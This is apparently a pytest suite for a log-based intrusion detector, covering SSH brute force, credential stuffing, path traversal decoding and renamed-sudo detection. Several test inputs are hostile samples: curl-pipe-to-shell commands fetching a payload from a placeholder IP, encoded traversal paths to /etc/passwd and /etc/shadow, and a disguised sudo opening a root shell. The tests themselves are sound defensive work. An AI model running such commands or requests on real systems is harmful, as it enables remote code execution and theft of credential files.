"""Tests for the detector: rolling-window signals and candidate promotion."""

from sentinel.detect import Detector

from factories import execve, http_request, ssh_failed, ssh_success, sudo


def test_failed_login_promotes_with_signals():
    det = Detector()
    det.process(ssh_failed(ts=1000.0))
    cand = det.process(ssh_failed(ts=1001.0))
    assert cand is not None
    assert "ssh_failed" in cand.reasons
    assert cand.signals["failed_count"] == 2


def test_burst_signals_count_within_window():
    det = Detector(window_s=600)
    cands = [det.process(ssh_failed(ts=1000.0 + i)) for i in range(6)]
    assert all(c is not None for c in cands)
    assert cands[-1].signals["failed_count"] == 6


def test_distinct_users_tracked():
    det = Detector()
    det.process(ssh_failed(ts=1000.0, user="root"))
    det.process(ssh_failed(ts=1001.0, user="admin"))
    cand = det.process(ssh_failed(ts=1002.0, user="postgres"))
    assert cand.signals["distinct_users"] == 3


def test_window_prunes_old_failures():
    det = Detector(window_s=600)
    for i in range(4):
        det.process(ssh_failed(ts=1000.0 + i))
    cand = det.process(ssh_failed(ts=2000.0))  # 1000s later, outside window
    assert cand.signals["failed_count"] == 1


def test_success_not_candidate_but_feeds_signals():
    det = Detector()
    det.process(ssh_failed(ts=1000.0))
    assert det.process(ssh_success(ts=1010.0)) is None
    cand = det.process(ssh_failed(ts=1020.0))
    assert cand.signals["recent_success"] is True


def test_traversal_path_promotes():
    det = Detector()
    det.process(http_request(ts=1000.0, path="/index.html"))
    cand = det.process(http_request(ts=1001.0, path="/../../etc/passwd"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons


def test_normal_requests_not_candidates():
    det = Detector()
    for i in range(10):
        assert det.process(http_request(ts=1000.0 + i, path=f"/page{i}.html")) is None


def test_rate_candidate_once_per_window():
    det = Detector(rate_threshold=15, window_s=600)
    rate_cands = []
    for i in range(18):
        cand = det.process(http_request(ts=1000.0 + i, path=f"/article/{i}"))
        if cand and "high_request_rate" in cand.reasons:
            rate_cands.append(cand)
    assert len(rate_cands) == 1
    assert rate_cands[0].signals["request_count"] == 16


def test_rate_candidate_survives_out_of_order_files():
    """Regression: replay ingests whole files, so a late-timestamp event from
    one IP must not pin the window cutoff for another IP's earlier events
    (a single global high-water mark would prune them all and the rate rule
    would never fire)."""
    det = Detector(rate_threshold=15, window_s=600)
    # A late event on another stream, ingested first (e.g. auth.log tail
    # ingested before an nginx.log that starts earlier in wall-clock time).
    det.process(http_request(ip="203.0.113.50", ts=9000.0, path="/late.html"))
    rate_cands = []
    for i in range(20):
        cand = det.process(http_request(ip="203.0.113.5", ts=1000.0 + i, path=f"/article/{i}"))
        if cand and "high_request_rate" in cand.reasons:
            rate_cands.append(cand)
    assert len(rate_cands) == 1
    assert rate_cands[0].signals["request_count"] == 16


def test_sudo_promotes():
    det = Detector()
    cand = det.process(sudo(ts=1000.0))
    assert cand is not None
    assert "sudo" in cand.reasons
    assert "suspicious_command_pattern" not in cand.reasons


def test_sudo_dangerous_command_flagged():
    det = Detector()
    cand = det.process(sudo(command="/usr/bin/curl http://203.0.113.99/payload.sh | /bin/sh", ts=1000.0))
    assert "suspicious_command_pattern" in cand.reasons


def test_suspicious_execve_promotes():
    det = Detector()
    cand = det.process(execve(command="sh -c curl http://203.0.113.99/p.sh|sh", ts=1000.0))
    assert cand is not None
    assert "suspicious_exec" in cand.reasons


def test_benign_execve_not_promoted():
    det = Detector()
    assert det.process(execve(command="ls -la /tmp", ts=1000.0)) is None


def test_double_encoded_traversal_promoted():
    """%252e decodes to %2e, then to '.'; two rounds must reveal the traversal."""
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/%252e%252e%252fetc/passwd"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons
    assert cand.signals["decoded_path"] == "/../etc/passwd"


def test_backslash_encoded_traversal_promoted():
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/..%5c..%5cboot.ini"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons
    assert cand.signals["decoded_path"] == "/../../boot.ini"


def test_literal_backslash_traversal_promoted():
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path=r"/..\..\windows\win.ini"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons


def test_partially_encoded_sensitive_path_promoted():
    """'/etc/%70asswd' only matches after decoding the 'p'."""
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/etc/%70asswd"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons
    assert cand.signals["decoded_path"] == "/etc/passwd"


def test_mixed_case_encoding_still_promoted():
    det = Detector()
    cand = det.process(http_request(ts=1000.0, path="/%2E%2E%2fetc/shadow"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons


def test_benign_paths_never_decode_matched():
    det = Detector()
    for path in ("/index.html", "/healthz", "/api/v1/users", "/static/app.js", "/.."):
        assert det.process(http_request(ts=1000.0, path=path)) is None, path


def test_decode_is_bounded_and_safe():
    """A pathological stack of encodings must not hang or raise."""
    from sentinel.detect import decode_path

    assert decode_path("%" + "25" * 50 + "2e")  # returns something, never raises
    assert decode_path("%c0%ae%c0%ae/etc")  # overlong UTF-8, no exception
    assert decode_path("") == ""


def test_renamed_sudo_execve_flagged_by_argv():
    """A renamed sudo is flagged by behavior (sudo-style args, odd path)."""
    det = Detector()
    cand = det.process(execve(
        command="/tmp/.cache/sud -u root",
        argv=["/tmp/.cache/sud", "-u", "root"],
        ts=1000.0,
    ))
    assert cand is not None
    assert "sudo_equivalent" in cand.reasons
    assert "sudo-style" in cand.signals["sudo_equivalent"]


def test_renamed_sudo_execve_command_fallback_split():
    """Without an argv field the detector falls back to splitting the command."""
    det = Detector()
    cand = det.process(execve(command="/var/tmp/.x/pk12 -i", ts=1000.0))
    assert cand is not None
    assert "sudo_equivalent" in cand.reasons


def test_system_sudo_not_flagged():
    det = Detector()
    assert "sudo_equivalent" not in _reasons(det, execve(
        command="/usr/bin/sudo -u root systemctl status nginx",
        argv=["/usr/bin/sudo", "-u", "root", "systemctl", "status", "nginx"],
        ts=1000.0,
    ))


def _reasons(det, event):
    cand = det.process(event)
    return cand.reasons if cand else []


def test_non_system_binary_without_sudoish_args_not_flagged():
    det = Detector()
    assert "sudo_equivalent" not in _reasons(det, execve(
        command="/tmp/helper.sh --verbose",
        argv=["/tmp/helper.sh", "--verbose"],
        ts=1000.0,
    ))


def test_bare_name_with_sudoish_flag_not_flagged():
    """A PATH-resolved bare name carries no location signal: 'journalctl
    -u service' uses a sudo-shaped flag but is ordinary admin tooling,
    and must not be judged a renamed sudo."""
    det = Detector()
    assert "sudo_equivalent" not in _reasons(det, execve(
        command="journalctl -u orders-api.service -n 50",
        argv=["journalctl", "-u", "orders-api.service", "-n", "50"],
        ts=1000.0,
    ))
    cand = det.process(
        sudo(command="journalctl -u orders-api.service -n 50", ts=1002.0)
    )
    assert cand is not None
    assert "sudo" in cand.reasons
    assert "sudo_equivalent" not in cand.reasons
    # Relative-path invocations stay path-qualified and keep flagging.
    assert "sudo_equivalent" in _reasons(det, execve(
        command="./collect.sh --user=root",
        argv=["./collect.sh", "--user=root"],
        ts=1004.0,
    ))


def test_sudo_log_renamed_binary_flagged():
    """The v0.1.0 holdout miss: sudo log line with a renamed binary."""
    det = Detector()
    cand = det.process(sudo(command="/tmp/.cache/sud -u root sh -i", ts=1000.0))
    assert cand is not None
    assert "sudo" in cand.reasons
    assert "sudo_equivalent" in cand.reasons


def test_sudo_log_routine_admin_not_flagged():
    det = Detector()
    cand = det.process(sudo(command="/usr/bin/systemctl restart myapp.service", ts=1000.0))
    assert cand is not None
    assert "sudo" in cand.reasons
    assert "sudo_equivalent" not in cand.reasons


# --- credential stuffing -------------------------------------------------

def _fail(det, ip, user, ts):
    return det.process(ssh_failed(ip=ip, user=user, ts=ts))


def test_stuffing_distinct_user_cardinality_promotes():
    """Four distinct usernames from one IP in the window is stuffing, even
    without any success: a typo involves one user, not four."""
    det = Detector()
    ip = "198.51.100.70"
    assert _fail(det, ip, "svc_backup", 1000.0) is not None  # plain ssh_failed
    assert _fail(det, ip, "jmorales", 1040.0) is not None
    assert _fail(det, ip, "tnguyen", 1080.0) is not None
    cand = _fail(det, ip, "roka", 1120.0)
    assert cand is not None and "credential_stuffing" in cand.reasons
    assert cand.signals["credential_stuffing"]["distinct_users"] == 4


def test_stuffing_success_amid_failures_does_not_demote():
    """A success among the failures is the attacker getting in, not evidence
    against the campaign: two distinct usernames plus a success promotes."""
    det = Detector()
    ip = "198.51.100.71"
    assert _fail(det, ip, "svc_backup", 1000.0) is not None
    assert _fail(det, ip, "svc_backup", 1040.0) is not None
    det.process(ssh_success(ip=ip, user="svc_backup", ts=1080.0))
    cand = _fail(det, ip, "jmorales", 1120.0)
    assert cand is not None and "credential_stuffing" in cand.reasons
    assert cand.signals["credential_stuffing"]["success_in_window"] is True


def test_single_user_typo_then_success_is_not_stuffing():
    det = Detector()
    ip = "198.51.100.72"
    assert _fail(det, ip, "vale", 1000.0) is not None
    det.process(ssh_success(ip=ip, user="vale", ts=1008.0))
    cand = _fail(det, ip, "vale", 1040.0)
    assert cand is not None
    assert "credential_stuffing" not in cand.reasons


def test_two_distinct_single_failures_no_success_not_stuffing():
    """Two users each failing once, no success: below every stuffing
    signature (shared-office NAT typos stay quiet)."""
    det = Detector()
    ip = "198.51.100.73"
    assert _fail(det, ip, "ops", 1000.0) is not None
    cand = _fail(det, ip, "vale", 1040.0)
    assert cand is not None
    assert "credential_stuffing" not in cand.reasons


def test_distributed_stuffing_across_subnet_ips_promotes():
    """Usernames rotating across several IPs in one /24 is distributed
    stuffing: no single IP crosses the per-IP thresholds, and repeat
    failures pinned to one IP alone would not fire either."""
    det = Detector()
    # 4 usernames, each failing twice from two different IPs; every IP sees
    # at most 3 distinct usernames, so no per-IP signature fires.
    plan = {
        "webmin": ["198.51.100.80", "198.51.100.81"],
        "oracle": ["198.51.100.80", "198.51.100.82"],
        "postgres": ["198.51.100.81", "198.51.100.82"],
        "admin": ["198.51.100.82", "198.51.100.80"],
    }
    ts = 2000.0
    last = None
    for user, ips in plan.items():
        for ip in ips:
            ts += 10.0
            last = _fail(det, ip, user, ts)
            assert last is not None
    assert last is not None and "credential_stuffing" in last.reasons
    sig = last.signals["credential_stuffing"]
    assert sig["subnet_cross_ip_users"] >= 4 and sig["subnet_ips"] >= 2


def test_repeat_failures_from_one_ip_alone_do_not_fire_subnet_rule():
    """A single IP repeating four usernames is a per-IP brute force, not
    distributed stuffing: the subnet signature must stay quiet (the per-IP
    cardinality rule is what catches it)."""
    det = Detector()
    ip = "198.51.100.90"
    ts = 2000.0
    for user in ["webmin", "oracle", "postgres", "admin"]:
        ts += 10.0
        det.process(ssh_failed(ip=ip, user=user, ts=ts))
    # Fifth failure, same user repeated from the SAME ip only:
    cand = _fail(det, ip, "webmin", ts + 10.0)
    assert cand is not None
    sig = cand.signals.get("credential_stuffing", {})
    # Promotion here (if any) must come from per-IP signatures, never the
    # distributed one: cross-IP users stay at zero with a single source IP.
    assert sig.get("subnet_cross_ip_users", 0) == 0 or "credential_stuffing" not in (cand.reasons or [])


def test_stuffing_window_expires():
    """Failures older than the stuffing window drop out of the count."""
    det = Detector(stuff_window_s=600.0)
    ip = "198.51.100.74"
    for i, user in enumerate(["a", "b", "c"]):
        _fail(det, ip, user, 1000.0 + i)
    # 3 users at t~1002, then a gap past the window before the 4th user.
    cand = _fail(det, ip, "d", 1000.0 + 601.0)
    assert cand is not None
    assert "credential_stuffing" not in cand.reasons